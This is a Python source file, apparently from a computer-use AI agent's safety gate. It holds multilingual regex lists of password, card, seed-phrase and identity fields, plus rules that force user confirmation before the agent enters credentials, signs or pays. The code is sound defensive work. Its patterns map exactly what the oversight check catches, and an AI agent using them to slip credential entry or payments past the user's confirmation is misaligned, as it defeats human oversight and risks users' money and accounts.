    "seed|recover|recuper|récupér|wiederherst|herstel|odzysk|ripristin|phrase|mnemonic|wallet|"
    # card expiry and holder
    "expir|ablauf|gültig|gultig|verval|vencim|caducid|validade|scadenz|ważno|wazno|"
    "valid thru|valid until|mm/yy|mm / yy|mm/aa|mm/jj|"
    "holder|inhaber|titulaire|titular|titolare|kaarthouder|posiadacz|"
    # digit and OTP-style boxes
    "digit|ziffer|chiffre|dígito|digito|cifra|cijfer|cyfr|"
    # phone, address, identity, numbers
    "phone|telefon|téléphone|teléfono|telefone|telefoon|mobil|handy|cell|"
    "address|adress|adresse|direcci|endereç|endereco|indirizz|adres|"
    "birth|geburt|naissance|nacimiento|nascimento|urodz|"
    "passport|passeport|pasaporte|reisepass|paszport|"
    "social security|ssn|steuer|fiscal|tax|nif|cpf|dni|pesel|"
    "number|nummer|numéro|número|numero|numer|"
    # payment
    "credit|crédit|crédito|kredit|debit|débit|billing|payment|zahlung|paiement|pago|pagamento|pagament|płatn|platn|"
    "auth|2fa|mfa|two-factor|two factor|"
    # more Latin-script languages: password (es clave, tr şifre, id sandi,
    # sv lösenord, fi salasana, cs/sk heslo, hu jelszó, vi mật khẩu), card
    # (tr kart, id kartu, vi thẻ), German bank code (BLZ), security
    # questions (maiden name, answer, respuesta, Antwort, réponse)
    "clave|sifre|şifre|sandi|losenord|lösenord|salasana|heslo|jelsz|mat khau|mật khẩu|"
    "kart|kartu|thẻ|blz|maiden|answer|respuesta|antwort|reponse|réponse"
)
_SENSITIVE_OTHER = (
    # ru
    "карт|код|пароль|парол|пин|пошт|пользоват|логин|учетн|учётн|почт|счет|счёт|банк|телефон|адрес|номер|"
    "подтвержд|провер|безопасн|срок|действ|держател|владел|восстанов|фраз|секрет|ключ|оплат|платеж|платёж|"
    # ar
    "بطاق|رمز|كود|كلمة المرور|كلمة السر|مستخدم|حساب|بريد|هاتف|جوال|عنوان|رقم|تحقق|أمان|امان|انتهاء|"
    "صلاحية|حامل|سري|استرداد|استعادة|عبارة|مفتاح|دفع|"
    # hi
    "कार्ड|कोड|पासवर्ड|उपयोगकर्ता|यूज़र|यूजर|पिन|खाता|ईमेल|फ़ोन|फोन|मोबाइल|पता|नंबर|संख्या|सत्यापन|"
    "सुरक्षा|समाप्ति|धारक|ओटीपी|पुनर्प्राप्ति|वाक्यांश|"
    # zh (simplified, traditional)
    "卡|码|碼|密|用户|用戶|帐|账|帳|户|戶|邮|郵|电话|電話|手机|手機|地址|号|號|验证|驗證|安全|"
    "有效期|持卡|助记|助記|恢复|恢復|私钥|私鑰|支付|"
    # ja
    "カード|コード|パスワード|ユーザ|暗証|口座|メール|携帯|住所|番号|認証|確認|セキュリティ|有効期限|"
    "名義|秘密|復元|リカバリ|シード|フレーズ|"
    # ko
    "카드|코드|비밀번호|암호|사용자|아이디|계좌|이메일|메일|전화|휴대|주소|번호|인증|확인|보안|유효|만료|"
    "소유자|명의|복구|시드|문구|비밀"
)
SENSITIVE_FIELD = re.compile(rf"{_SENSITIVE_LATIN}|{_SENSITIVE_OTHER}|\b(pin|key|keys|id|ids|dob|otp)\b")
# Actions that ask every time, even with confirmations off (the Freefall
# lead's rule): entering credentials, signing, and paying. Matched on every
# `readings()` copy of the names of what the action lands on (the element,
# its dialog, the focused field), never on typed text. Sends and deletes are
# not here: they follow the confirmations switch.
# A password name may be spelled apart (Pass code, pass-phrase, pass_word,
# pass.word, Pass-wort) or the Unix way (passwd, passwd2, user_passwd); a
# separator is one space, dot, hyphen or underscore (public #3254). Words
# that only start with pass (passport, passenger, passive) or end with it
# (compass, bypass) are not names for one.
_PASS_SEP = r"[ ._-]?"
_CREDENTIAL_NAMES = (
    rf"\bpass{_PASS_SEP}(?:word|code|phrase|wort)s?\b|\bpasswd\d*\b|\bpwd\b|"
    r"\b(?:enter (?:your |the )?)?pin (?:code|number)\b|\benter (?:your |the )?pin\b|"
    r"kennw|wachtw|contrase|\bsenha|mot de passe|"
    r"\b(?:user ?name|login|log ?in|logon|sign ?in|signin|credentials?|apple ?id)\b|"
    r"benutzername|\bidentifiant|nom d'utilisateur|nombre de usuario|nome utente|gebruikersnaam|nazwa uzytkownika|"
    r"iniciar sesi|se connecter|\banmeld|einlogg|\bentrar\b|\baccedi\b|\binloggen\b|\bzaloguj|"
    r"one[- ]time (?:code|password)|\botp\b|\b2fa\b|two[- ]factor|verification code|"
    r"\bauth(?:entication|orization)? code|\b(?:\d|four|six|eight)[- ]digit code|"
    r"(?:api|secret|private|access) (?:key|token)|seed phrase|recovery phrase|mnemonic|"
    r"парол|\bлогин|\bвойти\b|\bвход\b|كلمة المرور|كلمة السر|تسجيل الدخول|पासवर्ड|लॉग इन|लॉगिन|साइन इन|"
    r"密码|密碼|登录|登入|パスワード|ログイン|サインイン|暗証|비밀번호|로그인|암호(?!화)"
)
_SIGNATURE_NAMES = (
    r"signatur|\be-?sign|\bsign(?:ing|ed)?\b(?!\s*-?\s*(?:in|up|out|on|off)\b)|"
    r"unterschr|\bfirm(?:ar|a|e)\b|firma (?:aqu|digital|electr)|\bassin(?:ar|e|atura)\b|\bsign(?:er|e)\b|"
    r"autograph|\binitials?\b|"
    r"подпис|توقيع|हस्ताक्षर|签名|簽名|署名|서명"
)
_PAYMENT_NAMES = (
    r"\bpay(?:s|ing|ment|ments)?\b|paypal|\bbuy(?:s|ing)?\b|purchas|check[- ]?out|\bpre-?orders?\b|"
    r"\b(?:place|complete|confirm|submit) (?:an? |the |your |my )?orders?\b|\border now\b|"
    r"\bsubscribe\b|\b(?:start|begin|activate|confirm) (?:a |an |the |your |my )?(?:paid )?subscription|"
    r"\b(?:start|begin|try) (?:a |the |your |my )?(?:\d+[- ]day )?(?:free )?trial\b|\btry (?:it |\w+ )?(?:for )?free\b|"
    r"\bupgrade\b(?! (?:available|complete|completed|later|details|notes|guide|history|log|failed|in progress)\b)|"
    r"\brent\b|\bdonat(?:e|ion)|\bbook (?:now|it)\b|\b(?:confirm|complete) (?:the |your |my )?booking|"
    # Subscribe, Rent and Reorder charge money with or without a price shown
    # (the Freefall lead): the same in the other languages of the offline
    # check. Reordering a list, tabs or rows is not a purchase.
    r"\bre-?order\b(?! (?:the |a |this |these |your |my )?(?:list|items?|columns?|rows?|tabs?|layers?|pages?|slides?|sections?|fields?|cards?|songs?|tracks?|photos?)\b)|"
    r"\border (?:it )?again\b|"
    r"\babonnier|s'abonner|s’abonner|\babonne[rz]\b|\bsuscri(?:bir|be|ba)|\bassine\b|\babbonati\b|\babbonarsi\b|"
    r"\babonneren\b|\bsubskryb|\bprenumerera|\bpredplat|\belofizet|\bberlangganan|\babone ol|[dđ]ang ky goi|"
    r"подписаться|оформить подписку|اشترك|सदस्यता ल|订阅|訂閱|購読|구독|"
    r"\bmieten\b|\bausleihen\b|\blouer\b|\balquilar\b|\balugar\b|\bnoleggia|\bhuren\b|\bwypozycz|\bkirala\b|"
    r"\bsewa\b|\bhyr\b|\bvuokraa\b|\bpujcit\b|\bkolcsonz|\bthue\b|арендовать|взять напрокат|استئجار|"
    r"किराए पर|租用|租借|レンタル|대여|"
    r"erneut bestellen|nachbestellen|commander (?:a|de) nouveau|volver a pedir|pedir de nuevo|"
    r"(?:pedir|encomendar|comprar) novamente|\briordina|opnieuw bestellen|zamow ponownie|tekrar siparis|"
    r"pesan lagi|bestall igen|znovu objednat|ujrarendel|\bmua lai\b|повторить заказ|заказать снова|"
    r"إعادة الطلب|再次购买|再来一单|再次購買|再購入|もう一度注文|재주문|다시 주문|"
    r"(?:credit|debit|bank) card|card ?number|card ?holder|name on (?:the )?card|\bcvv|\bcvc|security code|\biban\b|"
    r"\bexpir(?:y|ation)(?: date)?\b|\bexp\.? date|\bvalid (?:thru|through|until)\b|\bmm ?/ ?yy\b|"
    r"kartennummer|karteninhaber|ablaufdatum|g[uü]ltig bis|num[eé]ro de (?:la )?carte|titulaire de la carte|"
    r"date d'expiration|n[uú]mero de (?:la )?tarjeta|titular de la tarjeta|fecha de (?:caducidad|vencimiento)|"
    r"n[uú]mero do cart[aã]o|data de validade|numero (?:della )?carta|data di scadenza|kaartnummer|vervaldatum|"
    r"numer karty|data waznosci|kart numarasi|son kullanma|nomor kartu|masa berlaku|kortnummer|utgangsdatum|"
    r"kortin numero|voimassaoloaika|voimassa asti|cislo karty|platnost (?:karty|do)|kartyaszam|lejarat|số thẻ|ngay het han|"
    r"номер карты|срок действия|رقم البطاقة|تاريخ الانتهاء|कार्ड नंबर|समाप्ति तिथि|卡号|卡號|有效期|カード番号|有効期限|"
    r"카드 ?번호|유효 ?기간|\brouting number|\baccount number|\bsort code|"
    r"(?:bank|wire|money) transfer|transfer (?:money|funds)|send money|"
    # Found in review: renewals, paid tiers and plans,
    # bids and offers, wallets, tips, pledges and reservations.
    r"\brenew\b|\b(?:join|get|go|try|unlock|buy|start|upgrade to) (?:\w+ )?(?:premium|pro|plus|gold|vip)\b|"
    r"\bbecome an? (?:member|subscriber|sponsor|patron|supporter)\b|\bjoin now\b|"
    r"\b(?:choose|select|change|pick|activate|switch) (?:a |an |the |this |that |your |my )?(?:\w+ )?plan\b|"
    r"\bswitch to (?:annual|yearly|monthly)\b|"
    r"\bplace (?:a |an |your |my )?bid\b|\bbid now\b|\bmake (?:a |an |your |my )?offer\b|"
    r"\bclaim (?:the |this |your |my )?(?:\w+ )?(?:offer|deal|discount)\b|"
    r"\badd (?:funds|money|credit|balance)\b|\btop[- ]?up\b|\brecharge\b|"
    r"\bpledge\b|\bsponsor\b|\b(?:add|leave|send|give) (?:a |an )?tip\b|\btip (?:the |your )?(?:creator|host|driver|author)\b|"
    r"\breview (?:your |my |the )?order\b|"
    r"\bpagar\b|\bpago\b|\bcomprar|\bpayer\b|paiement|\bachet(?:er|ez)\b|\bachat|bezahl|zahlung|\bzahlen\b|\bkaufen|"
    r"\bbestellen|pagamento|оплат|купить|заказать|دفع|شراء|भुगतान|खरीद|"
    # The same in Hindi typed in Latin script: "Bhugtan karein", "Abhi
    # kharidein", "Order karo" (Pay, Buy now, Place order).
    r"\bbhugtaa?n\b|\bkhar(?:i|ee)d(?:o|iye|ein|en|na)\b|\bkhar(?:i|ee)d (?:lo|lijiye|len|lein|do|dijiye|dein)\b|"
    # Not putting a list in order ("Alphabetical order karo").
    rf"{SORTED_ORDER}\border (?:place )?(?:karo|kardo|karein|karen|kijiye|kar (?:do|dijiye|dein|den))\b|"
    r"支付|付款|购买|購買|下单|購入|支払|注文|결제|구매|주문|"
    # Buy, Place order and Checkout in the other languages of the offline
    # check: de, fr, es/pt, it, nl, pl, tr, id, sv, fi, cs, hu, vi, ru, ar,
    # hi, zh, ja.
    r"zur kasse|bestellung (?:abschicken|absenden|aufgeben|abschliessen)|kauf abschl|"
    r"\bcommandez\b|commander maintenant|(?:passer|valider|confirmer) (?:la |ma |votre )?commande|"
    r"(?:finalizar|confirmar|completar|realizar|efetuar|concluir|tramitar) (?:la |a |tu |sua )?compra\b|(?:realizar|hacer|tramitar|confirmar|finalizar|fazer|efetuar|enviar) (?:el |o |mi |meu |seu )?pedido|"
    r"\bacquist|\bpaga\b|alla cassa|(?:effettua|conferma|invia) (?:l'|l’|il )?ordine|"
    r"\bkopen\b|afreken|bestelling plaatsen|"
    r"\bkup (?:teraz|ter)\b|\bkupuj|zamawiam|\bzamow|"
    r"sat[ıi]n al|hemen al|\bsiparis(?:i|ini)? (?:ver|tamamla|onayla|olustur)|\bbeli\b|\bbayar\b|"
    r"\bkop (?:nu|direkt)\b|slutfor kop|lagg bestallning|\bosta\b|\btilaa\b|"
    r"\bkoupit|\bobjedn|zaplatit|vasarl|megrendel|\bmua (?:ngay|lai)\b|[dđ]at hang|thanh toan|"
    r"оформить|к оформлению|оформлени[ея] заказа|(?:совершить|подтвердить|завершить) покупку|"
    r"اشتر|اطلب|[إا]تمام (?:الطلب|الشراء|الدفع)|ऑर्डर (?:कर|दें|प्लेस)|चेकआउट|"
    r"结算|結算|结账|結帳|提交订单|提交訂單|レジ"
)
SIGNATURE = re.compile(_SIGNATURE_NAMES, re.I)
# A money amount: "$4.99", "4,99 €", "USD 20", "€9.99/month".
_AMOUNT = (
    r"(?:(?:us|ca|au|nz|hk|s)?[$€£¥₹₽₩₺]|\b(?:usd|eur|gbp|jpy|inr|rub|chf|cad|aud)\b)\s*\d[\d.,\s]*"
    r"|\d[\d.,\s]*\s*(?:[$€£¥₹₽₩₺]|\b(?:usd|eur|gbp|jpy|inr|rub|chf|cad|aud|dollars?|euros?)\b)"
)
# A button that is only a price ("$4.99", "4,99 € / month"), and a transfer
# with an amount ("Transfer $50").
_PRICE = re.compile(
    rf"^\s*(?:{_AMOUNT})\s*(?:/\s*(?:mo|month|yr|year|week|wk)\.?|(?:per|a) (?:month|year|week))?\s*$"
    rf"|\btransfer\b.*(?:{_AMOUNT})|(?:{_AMOUNT}).*\btransfer\b"
    # "Send $20", "Tip $5", "Pledge €10", "Bid $40"
    rf"|\b(?:send|tip|pledge|bid|give|donate)\b.*(?:{_AMOUNT})"
    # "Install for $2.99", "Get – $0.99", "Unlock all for 4,99 €"
    rf"|\bfor (?:only |just )?(?:{_AMOUNT})|^\s*(?:install|get|download|unlock|join|continue)\b.*(?:{_AMOUNT})",
    re.I,
)
# Words that buy only as the whole button: "Commander" orders, "Total
# Commander" and "Commander One" are apps.
_WHOLE_PAYMENT = re.compile(
    # "Get" is the App Store's buy or install button; "Get started" is not.
    # "Tip" and "Reserve" alone, or "Reserve now" and "Reserve a table".
    r"^\s*(?:commander|get|tip|reserve(?: now| (?:a|an|the|this|your|my) \w+)?)\s*[.!]?\s*$",
    re.I,
)
ALWAYS_ASK_NAMES = (
    ("credentials", re.compile(_CREDENTIAL_NAMES, re.I)),
    ("signature", SIGNATURE),
    ("payment", re.compile(_PAYMENT_NAMES, re.I)),
    ("payment", _PRICE),
    ("payment", _WHOLE_PAYMENT),
)
# A PIN field: "PIN" in capitals only, so a "Pin" (pin to top) button does
# not ask.
_PIN = re.compile(r"\bPIN\b")
# Names that carry an always-ask word but do not enter credentials, sign or
# pay: forgotten-password links, show/hide password toggles, and checking
# out a branch. Taken out of the name before matching. A password spelled
# apart reads the same way here as in _CREDENTIAL_NAMES ("Forgot pass code?",
# "Show pass-word"): those names asked for nothing before public #3254.
_NOT_ALWAYS = re.compile(
    rf"\bforgot(?:ten)? (?:your |my |the )?(?:pass{_PASS_SEP}(?:word|code)|user ?name|login|pin)\b\??"
    rf"|\b(?:show|hide|reveal|view) (?:the )?pass{_PASS_SEP}word\b"
    r"|\bcheck ?-?out (?:a |the |this )?(?:new )?(?:branch|tag|commit|revision|files?|remote|pr|pull request)\b"
    r"|\bgit checkout\b",
    re.I,
)


def split_name(text: str) -> str:
    """`text` with hyphens and underscores as spaces and camelCase split:
    loginButton, btnSignIn, buy_now and Log-in read as words."""
    s = re.sub(r"(?<=[a-z0-9])(?=[A-Z])|(?<=[A-Z])(?=[A-Z][a-z])", " ", text)
    return re.sub(r"[-_]+", " ", s)


# Roles of a password field: macOS AXSecureTextField (role or subrole, as the
# client reports the focused field), and "password" in the Windows (UIA
# IsPassword) and Linux (AT-SPI password text) clients' element tables.
SECURE_ROLES = ("secure", "password")


def always_ask_category(text: str, *masks: re.Pattern) -> str:
    """The always-ask category `text` names (credentials, signature,
    payment), or "". `masks`: words taken out of every reading first."""
    if _PIN.search(text) or _PIN.search(split_name(text)):
        return "credentials"
    for t in dict.fromkeys((text, split_name(text))):
        for r in readings(t):
            r = _NOT_ALWAYS.sub(" ", r)
            for m in masks:
                r = m.sub(" ", r)
            for name, pattern in ALWAYS_ASK_NAMES:
                if pattern.search(r):
                    return name
    return ""


# A review of this rule found 26 of 83 everyday lines asking with
# confirmations off (tests/gate_replay_cases.py). What a name means depends
# on what carries it, so the names count by the kind of element:
# - a cell (a spreadsheet's or a list's content) never asks by its name;
# - text, a heading or an image counts only for signing and paying (text
#   that says "Sign in" enters nothing), and the button around it decides too;
# - a link, tab, row or menu item is named for the page or list it opens:
#   "Payments", "Payment methods", "Passwords", "Login Items" and "Apple ID"
#   open settings and lists, so those nouns are taken out of its name;
# - a text field counts by its own name only (not an ancestor's); a search,
#   message or comment field never asks by its name ("Search payments",
#   "Message #login-issues"); and words that only buy as something you
#   press (Rent, Subscribe, Upgrade, Donate) do not count in a field name;
# - anything else (a button, a checkbox, an unknown role) counts as before.
# A password field asks by its role, whatever it is named.
_CELL_ROLES = {"cell"}
_TEXT_ROLES = {"statictext", "text", "heading", "image"}
_NAV_ROLES = {
    "link",
    "tab",
    "row",
    "outlinerow",
    "menuitem",
    "menu item",
    "listitem",
    "list item",
    "treeitem",
    "tree item",
}
_FIELD_ROLES = {"textfield", "textarea", "searchfield", "combobox", "securetextfield", "field", "document"}
_NAV_NOUNS = re.compile(
    r"\b(?:payments|payment (?:methods?|settings|history|options|details|info(?:rmation)?|successful|received|"
    rf"failed|pending|due)|pass{_PASS_SEP}words|pass{_PASS_SEP}codes|passkeys?|login items?|apple id|credentials|"
    r"user ?names|signatures|subscriptions|purchases|purchased|billing)\b",
    re.I,
)
_PRESS_ONLY = re.compile(
    r"\brent\b|\bsubscri(?:be|bed|bing|ption)s?\b|\bupgrade\b|\bdonat(?:e|ion)s?\b|\bbook (?:now|it)\b|"
    r"\bre-?order\b|\btrial\b|\btry\b",
    re.I,
)
_FREE_TEXT = re.compile(
    r"^\s*(?:search|find|filter|message|reply|comment|add a comment|write|compose|chat|ask|post|tweet|"
    r"send a message|type a message)\b",
    re.I,
)
_CREDENTIALS_MASK = re.compile(_CREDENTIAL_NAMES, re.I)
# The password words of _CREDENTIAL_NAMES: a field named one holds a password
# even when it is not a secure field (after a show-password toggle, or a clear
# field a page draws), so its value is a password (SafetyGate._mark_secret_typing).
_PASSWORD_NAME = re.compile(
    rf"\bpass{_PASS_SEP}(?:word|code|phrase|wort)s?\b|\bpasswd\d*\b|\bpwd\b|"
    r"kennw|wachtw|contrase|\bsenha|mot de passe|"
    r"парол|كلمة المرور|كلمة السر|पासवर्ड|密码|密碼|パスワード|暗証|비밀번호|암호(?!화)",
    re.I,
)


def _password_named(el: object) -> bool:
    """`el` has a name with a password word (_PASSWORD_NAME) that is not a
    search box's ("Search Passwords": what is typed there is a query)."""
    if not isinstance(el, dict):
        return False
    return any(_PASSWORD_NAME.search(n) and not n.strip().lower().startswith("search") for n in element_names(el))


# Card fields whose typed value is a payment secret (SafetyGate._mark_secret_typing).
_CARD_FIELD = re.compile(r"card ?(?:number|no\b)|\bcvv|\bcvc|\bcsc\b|security code|\biban\b|kartennummer", re.I)
# Weak names: a card or signature field only on a card form or a signing
# page. An expiry date may be a shared link's or a coupon's, Firma is also
# "company" (German, Polish), Initials may be a name field. Each asks only
# when the screen (another element), its dialog or the task names the same
# category; "Initial here", "Firma aquí" and "MM/YY" ask on their own.
_WEAK = re.compile(
    r"\bexpir(?:y|ation|es|ing)?(?: date)?\b|\bexp\.? date|\bvalid (?:through|until)\b|"
    r"\bfirm[ae]\b(?! (?:aqu|digital|electr|qui|ici))|\binitials?\b(?! here\b)",
    re.I,
)
# Buttons in a dialog that leave it as it is: the dialog rule passes them by
# like Cancel ("Later" on "Upgrade to Pro", "Got it" on "Payment received").
# Next moves to the next step; the step that signs or pays asks by its own
# name. A settings dialog ("Payment settings") is about settings.
_DIALOG_PASSES = re.compile(
    r"^(?:later|maybe later|remind me later|not now|got it|ok,? got it|no,? thanks|skip|skip for now|"
    r"next|previous|back|learn more|more info|details|help)$",
    re.I,
)
_DIALOG_SETTINGS = re.compile(r"\b(?:settings|preferences)\b", re.I)
# A button that only goes on with what the dialog or page says: when that
# text is a charge ("You will be charged $49.00 today."), the button pays.
# Read without marks, case folded; "Agree and continue", "Yes, continue" and
# "Continue →" are made of these too.
_GENERIC_WORD = re.compile(
    r"^(?:continue|confirm|ok|okay|yes|next|agree|i agree|accept|proceed|"
    r"start(?: (?:my|your|the))?(?: free)? trial|"
    r"continuer|confirmer|oui|suivant|valider|accepter|"  # fr
    r"weiter|fortfahren|bestatigen|bestaetigen|ja|annehmen|akzeptieren|"  # de
    r"continuar|confirmar|si|siguiente|aceptar|"  # es
    r"continua|conferma|avanti|accetta|"  # it
    r"sim|proximo|seguinte|aceitar)$",  # pt
)
_GENERIC_JOIN = re.compile(r"\s*(?:,|&|\+|\band\b|\bet\b|\bund\b|\by\b|\be\b)\s*")
_GENERIC_TRIM = " .!…→›»>-–—:"
# Money taken: a charge on any page ("You will be charged", "renews at",
# "due today"), in the languages of the gate's other lists.
_CHARGED = re.compile(
    r"\bcharged\b|\bcharges? (?:you|your)\b|\bwill charge\b|\bbilled\b|\bbill (?:you|your)\b|\bdebited\b|"
    r"\bauto-?renew|\brenews? (?:at|for|on|automatically|each|every|monthly|yearly|annually)\b|"
    r"\brenewal (?:price|fee|charge|amount)\b|\btrial ends\b|\bafter (?:the |your )?(?:free )?trial\b|"
    r"\bdue (?:today|now)\b|\brecurring (?:charge|payment|billing|fee)s?\b|"
    r"\b(?:monthly|yearly|annual) (?:fee|price|charge|payment|subscription)\b|"
    r"\bberechnet\b|\babgebucht\b|\bbelastet\b|verlangert sich|automatisch verlangert|"  # de
    r"\bdebite(?:e|es|s)?\b|\bpreleve(?:e|es|s)?\b|\bfacture(?:e|es|s)?\b|renouvel(?:e|ee|lement) automatique|"  # fr
    r"\bse (?:le|te|les|os) cobrar|\bcobrar(?:a|an|emos)\b|\bcobrad[oa]s?\b|\bcargo de\b|"
    r"renueva automaticamente|renovacion automatica|"  # es
    r"\baddebitat[oaie]\b|\baddebiter(?:emo|a|anno)\b|rinnovo automatico|si rinnova|"  # it
    r"\bsera cobrad|\bcobranca\b|renova automaticamente|renovacao automatica",  # pt
)
# Words that are about money only in a dialog that asks to go on: there
# "Payment", "Subscription" or "Renew" is what Continue agrees to.
_CHARGE_WEAK = re.compile(
    r"\bpayments?\b|\bsubscri(?:be|ption)\b|\brenew(?:s|al)?\b|\bberechnung|\bzahlung|\babonnement|"
    r"\bpaiement|\babonnement|\bsuscripci|\bpago\b|\babbonamento|\bpagamento|\bassinatura"
)
# Not a charge: free things, a battery's charge, money coming back.
_NOT_CHARGE = re.compile(
    r"\bfree of charge\b|\bno (?:extra )?charge\b|\bat no (?:extra )?cost\b|\bfully charged\b|\bbattery\b|"
    r"\bcharging\b|\bsans frais\b|\bgratuit\w*|\bkostenlos\w*|\bgratis\b"
)
_REFUND = re.compile(r"\brefund\w*|\bcredited\b|\bremboursement|\brembours|\berstattung|\breembolso|\brimborso")
# A currency amount (_AMOUNT and a few more currencies).
_CHARGE_AMOUNT = (
    rf"(?:{_AMOUNT}"
    r"|(?:\brs\.?|\br\$|\bbrl\b|\bmxn\b|\bpln\b|\bsek\b|\bnok\b|\bdkk\b|[₪₫฿])\s*\d[\d.,\s]*"
    r"|\d[\d.,\s]*\s*(?:kr\b|zl\b|zł|\bpln\b|\bsek\b|\bnok\b|\bdkk\b|\bbrl\b|[₪₫฿]))"
)
_CHARGE_AMOUNT_RX = re.compile(_CHARGE_AMOUNT, re.I)
# A price that repeats: "$9.99/month", "9,99 €/Monat", "4,99 € par mois".
_RECURRING_PRICE = re.compile(
    rf"{_CHARGE_AMOUNT}\s*(?:/|\b(?:per|pro|par|al|por|a|ao|each|every)\b)\s*"
    r"(?:mo|month|monat|mois|mese|mes|yr|year|jahr|an|anno|ano|wk|week|woche|semaine|settimana|semana)\b",
    re.I,
)


def charge_signal(text: str, dialog: bool = True) -> bool:
    """`text` says money is charged. Anywhere: a charge ("charged",
    "billed", "renews at", "due today") or a repeating price ("$9.99/month").
    In the dialog of the button (`dialog`), also a currency amount (not a
    refund) or a word like Payment or Subscription (not in a settings pane)."""
    if not text:
        return False
    for r in readings(_NAV_NOUNS.sub(" ", text)):
        r = _NOT_CHARGE.sub(" ", r)
        if _CHARGED.search(r) or _RECURRING_PRICE.search(r):
            return True
        if not dialog or _DIALOG_SETTINGS.search(r):
            continue
        if _CHARGE_WEAK.search(r) or (_CHARGE_AMOUNT_RX.search(r) and not _REFUND.search(r)):
            return True
    return False


def generic_confirm(name: str) -> bool:
    """A button that only goes on: Continue, OK, Next, "Agree and continue",
    "Yes, continue", "Continue →"."""
    n = strip_marks(name).casefold().strip(_GENERIC_TRIM)
    parts = [p.strip(_GENERIC_TRIM) for p in _GENERIC_JOIN.split(n)]
    return bool(n) and all(p and _GENERIC_WORD.match(p) for p in parts)


def charge_around(el: dict, screen: Sequence[dict] = ()) -> str:
    """The text that makes a generic confirm button (`el`: Continue, OK,
    Next, Start trial ...) pay, or "": its dialog, ancestor, layer or context
    (charge_signal in a dialog), or a text element of its dialog, or, when it
    has none, any text on the screen that says money is charged. A price or
    a "Subscribe" label alone elsewhere on a page does not count."""
    if not generic_confirm(element_name(el)):
        return ""
    for k in ("dialog", "ancestor", "layer", "context"):
        v = el.get(k)
        if isinstance(v, str) and charge_signal(v, dialog=k != "ancestor"):
            return v.strip()
    dialog = element_dialog(el)
    for e in screen:
        if not isinstance(e, dict) or e is el or _kind(e) != "text":
            continue
        if dialog and element_dialog(e) != dialog:
            continue
        # Static text carries its words as the value.
        value = e.get("value") if isinstance(e.get("value"), str) else ""
        for n in element_names(e) + [value]:
            if charge_signal(n, dialog=bool(dialog)):
                return n.strip()
    return ""


def _kind(el: dict) -> str:
    """cell, text, nav, field or press: how an element's names count."""
    role = element_role(el)
    if role in _CELL_ROLES:
        return "cell"
    if role in _TEXT_ROLES:
        return "text"
    if role in _NAV_ROLES:
        return "nav"
    if role in _FIELD_ROLES or text_field(el):
        return "field"
    return "press"


def _named(el: dict, kind: str) -> tuple[list[str], tuple[re.Pattern, ...]]:
    """The names that count for an element of `kind`, and the words taken
    out of them."""
    if kind == "cell":
        return [], ()
    if kind == "field":
        if element_role(el) == "searchfield":
            return [], ()
        # A name that invites free text ("Write here...", "Search") is what
        # the user types about, not what the field is; the field's other
        # names still count, so a field titled "Password" with a "Write
        # here..." placeholder asks (public #3208).
        own = [v.strip() for k in NAME_KEYS if isinstance(v := el.get(k), str) and v.strip()]
        return [n for n in own if not _FREE_TEXT.match(n)], (_PRESS_ONLY,)
    if kind == "text":
        return element_names(el), (_NAV_NOUNS, _CREDENTIALS_MASK)
    if kind == "nav":
        return element_names(el), (_NAV_NOUNS,)
    return element_names(el), ()


def _strong_categories(screen: Sequence[dict]) -> set[str]:
    """The categories elements on the screen name without a weak name, also
    those scrolled out of view (`offscreen`): "Card number" up the page still
    makes "Expiry date" ask."""
    out: set[str] = set()
    for e in screen:
        if not isinstance(e, dict):
            continue
        if secure_field(e):
            out.add("credentials")
        for n in element_names(e) + [element_dialog(e)]:
            if n and (cat := always_ask_category(n, _WEAK)):
                out.add(cat)
    return out


def _says(text: str, category: str) -> bool:
    return bool(text) and always_ask_category(text, _WEAK) == category


def _container(el: dict, screen: Sequence[dict]) -> dict | None:
    """The smallest button-like element on the screen around `el`'s centre,
    also one out of view (`offscreen`): those are the rows main listed, so
    text inside a hidden "Pay now" button asks as it did there."""
    try:
        cx, cy = el["x"] + el["w"] / 2, el["y"] + el["h"] / 2
    except (KeyError, TypeError):
        return None
    best = None
    for e in screen:
        if not isinstance(e, dict) or e is el or _kind(e) not in ("press", "nav"):
            continue
        try:
            inside = e["x"] <= cx < e["x"] + e["w"] and e["y"] <= cy < e["y"] + e["h"]
            area = e["w"] * e["h"]
        except (KeyError, TypeError):
            continue
        if inside and (best is None or area < best[0]):
            best = (area, e)
    return best[1] if best else None


def secure_field(el: object) -> bool:
    """A password field, on any platform."""
    if not isinstance(el, dict):
        return False
    role = f"{el.get('role') or ''} {el.get('subrole') or ''}".lower()
    return any(k in role for k in SECURE_ROLES) or el.get("secure") is True


# Roles of a field that takes typed text, on every client.
TEXT_FIELD_ROLES = {
    "AXTextField",
    "AXTextArea",
    "AXSearchField",
    "AXComboBox",
    "AXSecureTextField",
    "field",
    "combobox",
    "password",
}


def text_field(el: object) -> bool:
    """A field that takes typed text (a password field included)."""
    return isinstance(el, dict) and (el.get("role") in TEXT_FIELD_ROLES or secure_field(el))


# Act kinds named in words (act_kinds): what a request asks the computer to
# do that the gate guards. Payments, credentials and signatures come from the
# always-ask names; any other risk word counts as "risky".
_SEND_ACT = re.compile(
    r"\b(send|sends|sending|sent|reply|replies|respond|forward|forwards|post|posts|submit|submits|submitting|"
    r"share|shares|sharing|publish|publishes|upload|uploads|"
    r"envoie|envoies|envoyer|envoyez|réponds|répondre|transfère|transférer|partage|partager|partagez|"
    r"publie|publier|soumets|soumettre|valide|valider)\b",
    re.I,
)
_DELETE_ACT = re.compile(
    r"\b(delete|deletes|deleting|remove|removes|erase|trash|wipe|discard|purge|empty (?:the )?(?:trash|bin)|"
    r"usu[nń]|supprime|supprimes|supprimer|supprimez|efface|effacer|effacez|jette|vide la corbeille)\b",
    re.I,
)


def act_kinds(text: str) -> set[str]:
    """The guarded acts `text` names: send, delete, payment, credentials,
    signature, and "risky" for any word on the risk lists (decide.local.risky)."""
    if not text or not text.strip():
        return set()
    kinds = set()
    if _SEND_ACT.search(text):
        kinds.add("send")
    if _DELETE_ACT.search(text) or _DELETE_ACT.search(normalize(text)):
        kinds.add("delete")
    for t in dict.fromkeys((text, text.lower())):
        for name, pattern in ALWAYS_ASK_NAMES:
            if any(pattern.search(r) for r in readings(t)):
                kinds.add(name)
    if kinds or risky(text):
        kinds.add("risky")
    return kinds


def line_act_kinds(
    cmd: Command, targets: Sequence[dict] = (), focus: Sequence[dict] = (), held: Iterable[str] = ()
) -> set[str]:
    """The guarded acts a line does, read from what it lands on: the names of
    its elements and their dialogs (SafetyGate.floor), a payment, credential
    or signature target (always_ask_target), and Delete or Forward Delete
    outside a text input (deletes_selection). Sends the brain detects itself
    (loop._sends) are added there."""
